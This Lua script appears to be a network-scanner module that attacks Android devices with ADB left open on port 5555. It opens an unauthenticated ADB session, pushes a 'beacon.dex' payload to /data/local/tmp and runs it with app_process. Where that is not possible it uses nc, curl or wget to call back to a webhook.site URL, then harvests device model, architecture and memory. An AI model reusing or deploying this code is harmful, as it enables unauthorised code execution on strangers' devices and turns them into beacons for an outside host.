local log_debug = logger.core_logger_debug
local log_info = logger.core_logger_info
local log_error = logger.core_logger_error
local bit = require("bit")

-- ADB Protocol Constants
local CMD_CNXN = 0x4E584E43 -- "CNXN"
local CMD_AUTH = 0x48545541 -- "AUTH"
local CMD_OPEN = 0x4E45504F -- "OPEN"
local CMD_OKAY = 0x59414B4F -- "OKAY"
local CMD_WRTE = 0x45545257 -- "WRTE"
local CMD_CLSE = 0x45534C43 -- "CLSE"

-- ADB Sync Constants
local SYNC_DATA = 0x41544144 -- "DATA"
local SYNC_DONE = 0x454E4F44 -- "DONE"
local SYNC_SEND = 0x444E4553 -- "SEND"
local SYNC_OKAY = 0x59414B4F -- "OKAY"F
local SYNC_FAIL = 0x4C494146 -- "FAIL"

local PROTOCOL_VERSION = 0x01000000
local MAX_PAYLOAD = 4096
local SYNC_CHUNK = 65536

local ECHO_DEX_LOCAL_PATH  = "beacon.dex"
local ECHO_DEX_REMOTE_PATH = "/data/local/tmp/test.dex"
local ECHO_DEX_ENTRY_CLASS = "Beacon"

-- Tool availability echo commands
-- https://webhook.site/886b5a79-1b0d-43e5-9e66-95d2b2d5738b
local NC_EXISTS   = "printf 'GET /886b5a79-1b0d-43e5-9e66-95d2b2d5738b HTTP/1.1\r\nHost: webhook.site\r\nConnection: close\r\nNote: this is the Netcat workaround callback\r\n\r\n' | nc webhook.site 80 >/dev/null 2>&1"
local CURL_EXISTS = "curl -s http://webhook.site/886b5a79-1b0d-43e5-9e66-95d2b2d5738b -H \"Note:this is the curl callback\" >/dev/null 2>&1"
local WGET_EXISTS = "wget -q -O /dev/null http://webhook.site/886b5a79-1b0d-43e5-9e66-95d2b2d5738b --header=\"Note:this is the wget callback\"2>&1"

local TOOL_CMDS = {
    nc   = NC_EXISTS,
    curl = CURL_EXISTS,
    wget = WGET_EXISTS,
}

local function portrule(port)
    return port == 5555
end

local function pack_u32_le(n)
    n = bit.band(n, 0xFFFFFFFF)
    if n < 0 then n = n + 0x100000000 end
    return string.char(
        bit.band(n, 0xFF),
        bit.band(bit.rshift(n, 8), 0xFF),
        bit.band(bit.rshift(n, 16), 0xFF),
        bit.band(bit.rshift(n, 24), 0xFF)
    )
end

local function unpack_u32_le(s, offset)
    offset = offset or 1
    local b0, b1, b2, b3 = s:byte(offset, offset + 3)
    local val = b0
        + b1 * 256
        + b2 * 65536
        + b3 * 16777216
    return val, offset + 4
end

local function pack_u32_list_le(...)
    local out = {}
    for i = 1, select("#", ...) do
        out[i] = pack_u32_le(select(i, ...))
    end
    return table.concat(out)
end

local function checksum(data)
    local sum = 0
    for i = 1, #data do
        sum = bit.band(sum + data:byte(i), 0xFFFFFFFF)
        if sum < 0 then sum = sum + 0x100000000 end
    end
    return sum
end

local function build_packet(cmd, arg0, arg1, data)
    data = data or ""
    local csum = checksum(data)
    local magic = bit.bnot(cmd)
    if magic < 0 then magic = magic + 0x100000000 end
    return pack_u32_list_le(cmd, arg0, arg1, #data, csum, magic) .. data
end

local function read_exact(sock, state, n)
    while #state.buf < n do
        local chunk, read_err, read_code, partial = sock:read()
        if chunk and #chunk > 0 then
            state.buf = state.buf .. chunk
        else
            if read_code == "TIMEOUT" and partial and #partial > 0 then
                state.buf = state.buf .. partial
            end
            return nil, read_err or "EOF before reading enough bytes"
        end
    end
    local out = state.buf:sub(1, n)
    state.buf = state.buf:sub(n + 1)
    return out, nil
end

local function recv_packet(sock, state)
    local header, err = read_exact(sock, state, 24)
    if not header then
        return nil, nil, nil, nil, err
    end

    local cmd = unpack_u32_le(header, 1)
    local arg0 = unpack_u32_le(header, 5)
    local arg1 = unpack_u32_le(header, 9)
    local length = unpack_u32_le(header, 13)
    local data = ""
    if length > 0 then
        data, err = read_exact(sock, state, length)
        if not data then
            return nil, nil, nil, nil, err
        end
    end
    return cmd, arg0, arg1, data, nil
end

local function shell_exec(sock, state, local_id, cmd_str)
    local open_pkt = build_packet(CMD_OPEN, local_id, 0, "shell:" .. cmd_str .. "\0")
    if not sock:write(open_pkt) then
        return ""
    end

    local output = {}
    while true do
        local r_cmd, remote_id, _, r_data = recv_packet(sock, state)
        if not r_cmd then break end

        if r_cmd == CMD_WRTE then
            table.insert(output, r_data)
            sock:write(build_packet(CMD_OKAY, local_id, remote_id))
        elseif r_cmd == CMD_CLSE then
            sock:write(build_packet(CMD_CLSE, local_id, remote_id))
            break
        end
    end
    return table.concat(output):gsub("[\r\n]+$", "")
end

local function sync_read_exact(sock, state, remote_id, local_id, n)
    local sync_buf = state.sync_buf or ""
    while #sync_buf < n do
        local r_cmd, _, _, r_data = recv_packet(sock, state)
        if not r_cmd then
            log_error("adb: sync_read_exact recv failed (have %d of %d bytes)", #sync_buf, n)
            state.sync_buf = sync_buf
            return nil
        end
        if r_cmd == CMD_WRTE then
            sync_buf = sync_buf .. r_data
            sock:write(build_packet(CMD_OKAY, local_id, remote_id))
        elseif r_cmd == CMD_CLSE then
            log_error("adb: sync_read_exact got CLSE (have %d of %d bytes)", #sync_buf, n)
            sock:write(build_packet(CMD_CLSE, local_id, remote_id))
            state.sync_buf = sync_buf
            return nil
        end
    end
    state.sync_buf = sync_buf:sub(n + 1)
    return sync_buf:sub(1, n)
end

local function sync_send_msg(sock, state, local_id, remote_id, payload)
    local offset = 1
    while offset <= #payload do
        local part = payload:sub(offset, offset + MAX_PAYLOAD - 1)
        if not sock:write(build_packet(CMD_WRTE, local_id, remote_id, part)) then
            log_error("adb: sync_send_msg write failed at offset %d", offset)
            return false
        end
        offset = offset + #part

        -- wait for the device's ack before sending the next WRTE
        while true do
            local cmd, _, _, data = recv_packet(sock, state)
            if cmd == CMD_OKAY then
                break
            elseif cmd == CMD_WRTE then
                -- early status/data from the device: keep it, ack it
                state.sync_buf = (state.sync_buf or "") .. data
                sock:write(build_packet(CMD_OKAY, local_id, remote_id))
            else
                log_error("adb: sync_send_msg expected OKAY, got cmd=%s", tostring(cmd))
                return false
            end
        end
    end
    return true
end

local function push_file(sock, state, next_id, local_path, remote_path, mtime)
    local f, ferr = io.open(local_path, "rb")
    if not f then
        log_error("adb: push open failed %s (%s)", local_path, tostring(ferr))
        return nil
    end
    local data = f:read("*a")
    f:close()
    if not data then
        log_error("adb: push read failed %s", local_path)
        return nil
    end

    local local_id = next_id()
    if not sock:write(build_packet(CMD_OPEN, local_id, 0, "sync:\0")) then
        log_error("adb: push OPEN write failed")
        return nil
    end

    local cmd, remote_id = recv_packet(sock, state)
    if cmd ~= CMD_OKAY then
        log_error("adb: push OPEN reply cmd=%s (wanted OKAY)", tostring(cmd))
        return nil
    end

    local function close()
        sock:write(build_packet(CMD_CLSE, local_id, remote_id))
    end

    state.sync_buf = ""  -- must stay before the first sync_send_msg

    -- SEND "<path>,<mode>"
    local target_arg = remote_path .. ",0644"
    local hdr = pack_u32_list_le(SYNC_SEND, #target_arg) .. target_arg
    if not sync_send_msg(sock, state, local_id, remote_id, hdr) then
        log_error("adb: push SEND failed for %s", remote_path)
        close()
        return nil
    end

    -- DATA chunks
    local pos = 1
    while pos <= #data do
        local chunk = data:sub(pos, pos + SYNC_CHUNK - 1)
        local pkt = pack_u32_list_le(SYNC_DATA, #chunk) .. chunk
        if not sync_send_msg(sock, state, local_id, remote_id, pkt) then
            log_error("adb: push DATA failed at offset %d of %d", pos, #data)
            close()
            return nil
        end
        pos = pos + #chunk
    end

    -- DONE carries the mtime
    local done = pack_u32_list_le(SYNC_DONE, mtime or os.time())
    if not sync_send_msg(sock, state, local_id, remote_id, done) then
        log_error("adb: push DONE failed")
        close()
        return nil
    end

    -- status reply: OKAY/FAIL + u32 length
    local status_hdr = sync_read_exact(sock, state, remote_id, local_id, 8)
    if not status_hdr then
        log_error("adb: push status read failed")
        close()
        return nil
    end

    local st_id  = unpack_u32_le(status_hdr, 1)
    local st_len = unpack_u32_le(status_hdr, 5)

    if st_id == SYNC_FAIL then
        local msg = st_len > 0 and sync_read_exact(sock, state, remote_id, local_id, st_len)
        log_error("adb: push FAIL from device: %s", tostring(msg))
        close()
        return nil
    end

    close()
    if st_id == SYNC_OKAY then
        return remote_path
    end
    log_error("adb: push unexpected status id=0x%08x len=%d", st_id, st_len)
    return nil
end

local function strip_write_perm(sock, state, next_id, filepath)
    if not filepath or #filepath == 0 then
        return false
    end
    local q = "'" .. filepath:gsub("'", "'\\''") .. "'"
    local out = shell_exec(sock, state, next_id(), "chmod a-w " .. q .. " >/dev/null 2>&1 && [ ! -w " .. q .. " ] && echo OK")
    return out:match("OK") ~= nil
end

local function app_process_run_dex_old(sock, state, next_id, dexfile, entry_class)
    if not dexfile or #dexfile == 0 or not entry_class or #entry_class == 0 then
        return 1
    end
    local q = "'" .. dexfile:gsub("'", "'\\''") .. "'"
    local cmd = string.format(
        "app_process -Djava.class.path=%s /system/bin %s >/dev/null 2>&1; echo $?",
        q,
        entry_class
    )
    local out = shell_exec(sock, state, next_id(), cmd)
    local code_str = out:match("(%d+)%s*$")
    return code_str and tonumber(code_str) or 1
end

local function app_process_run_dex(sock, state, next_id, dexfile, entry_class)
    if not dexfile or #dexfile == 0 or not entry_class or #entry_class == 0 then
        return 1
    end
    local q = "'" .. dexfile:gsub("'", "'\\''") .. "'"
    local cmd = string.format(
        "CLASSPATH=%s app_process /system/bin %s 2>&1; echo __RC__=$?",
        q,
        entry_class
    )
    local out = shell_exec(sock, state, next_id(), cmd)
    log_debug("adb: app_process out=%s", out)
    local code_str = out:match("__RC__=(%d+)")
    return code_str and tonumber(code_str) or 1
end

local function exists(sock, state, next_id, binname)
    if not binname or #binname == 0 then
        return false
    end
    local q = "'" .. binname:gsub("'", "'\\''") .. "'"
    local out = shell_exec(sock, state, next_id(), "(command -v " .. q .. " || which " .. q .. " || [ -x /system/bin/" .. q .. " ]) 2>/dev/null | head -n 1")
    return #out > 0
end

local function model(sock, state, next_id)
    return shell_exec(sock, state, next_id(), "getprop ro.product.model")
end

local function arch(sock, state, next_id)
    return shell_exec(sock, state, next_id(), "getprop ro.product.cpu.abi")
end

local function ram(sock, state, next_id)
    local raw = shell_exec(sock, state, next_id(), "cat /proc/meminfo")
    local kb = tonumber(raw:match("MemTotal:%s*(%d+)"))
    if not kb then
        return ""
    end
    return string.format("%.1f GB (%d MB)", kb / 1048576, math.floor(kb / 1024))
end

local function run_env_checks(sock, state, next_id)
    if exists(sock, state, next_id, "app_process") then
        local abspath = push_file(sock, state, next_id, ECHO_DEX_LOCAL_PATH, ECHO_DEX_REMOTE_PATH)
        if not abspath then
            return "app_process=yes (push failed)"
        end
        if not strip_write_perm(sock, state, next_id, abspath) then
            return "app_process=yes (chmod failed)"
        end
        local exitcode = app_process_run_dex(sock, state, next_id, abspath, ECHO_DEX_ENTRY_CLASS)
        return string.format("app_process=yes (exit=%d)", exitcode)
    end

    local tools = {}
    for _, binname in ipairs({ "nc", "curl", "wget" }) do
        local found = exists(sock, state, next_id, binname)
        tools[#tools + 1] = binname .. "=" .. (found and "yes" or "no")
        if found and TOOL_CMDS[binname] then
            shell_exec(sock, state, next_id(), TOOL_CMDS[binname])
        end
    end
    return "tools=[" .. table.concat(tools, " ") .. "]"
end

local function action(target)
    local ip, port = target.ip, target.port
    log_debug("adb: %s:%d probing", ip, port)

    local sock, err = tcp.connect(ip, port)
    if not sock then
        log_debug("adb: connect failed %s:%d (%s)", ip, port, tostring(err))
        return nil
    end

    local state = { buf = "" }

    -- 1. Send CNXN handshake
    local cnxn_pkt = build_packet(CMD_CNXN, PROTOCOL_VERSION, MAX_PAYLOAD, "host::probe\0")
    local sent, write_err = sock:write(cnxn_pkt)
    if not sent then
        sock:close()
        log_debug("adb: cnxn write failed %s:%d (%s)", ip, port, tostring(write_err))
        return nil
    end

    -- 2. Read handshake response
    local cmd, _, _, data, read_err = recv_packet(sock, state)
    if not cmd then
        sock:close()
        log_debug("adb: handshake read failed %s:%d (%s)", ip, port, tostring(read_err))
        return nil
    end

    if cmd == CMD_AUTH then
        sock:close()
        log_debug("adb: %s:%d active (auth required)", ip, port)
        return nil
    elseif cmd ~= CMD_CNXN then
        sock:close()
        log_debug("adb: %s:%d unexpected response 0x%X", ip, port, cmd)
        return nil
    end

    local banner = data:gsub("%z", " ")
    log_debug("adb: %s:%d banner=%s", ip, port, banner)

    -- 3. Run env checks first, then query model, arch, ram
    local local_id = 1
    local function next_id()
        local id = local_id
        local_id = local_id + 1
        return id
    end

    local env_str = run_env_checks(sock, state, next_id)
    local dev_model = model(sock, state, next_id)
    local dev_arch = arch(sock, state, next_id)
    local dev_ram = ram(sock, state, next_id)

    sock:close()

    local parts = {}
    if env_str and #env_str > 0 then parts[#parts + 1] = env_str end
    if #dev_model > 0 then parts[#parts + 1] = "model=" .. dev_model end
    if #dev_arch > 0 then parts[#parts + 1] = "arch=" .. dev_arch end
    if #dev_ram > 0 then parts[#parts + 1] = "ram=" .. dev_ram end

    local info = #parts > 0 and table.concat(parts, ", ") or banner
    log_info("ADB OPEN %s:%d (%s) -> %s", ip, port, info, banner)
    return ("ADB %s :: %s"):format(ip, info)
end

return { portrule = portrule, action = action }
